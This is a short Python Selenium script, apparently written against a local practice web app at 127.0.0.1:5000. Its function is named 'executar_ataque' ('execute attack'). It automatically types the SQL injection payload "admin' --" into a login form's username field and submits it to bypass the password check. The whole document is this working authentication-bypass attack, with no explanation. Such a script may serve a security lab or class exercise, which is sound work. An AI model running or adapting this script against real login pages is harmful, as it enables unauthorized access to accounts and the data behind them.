from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By
from webdriver_manager.chrome import ChromeDriverManager
import time

def executar_ataque():

    service = Service(ChromeDriverManager().install())
    driver = webdriver.Chrome(service=service)

    try:

        driver.get("http://127.0.0.1:5000")
        time.sleep(1)

        payload = "admin' --"
        driver.find_element(By.NAME, "username").send_keys(payload)
        driver.find_element(By.NAME, "password").send_keys("qualquer_senha")
        
        driver.find_element(By.TAG_NAME, "button").click()
        time.sleep(2)


    finally:
        driver.quit()

if __name__ == "__main__":
    executar_ataque()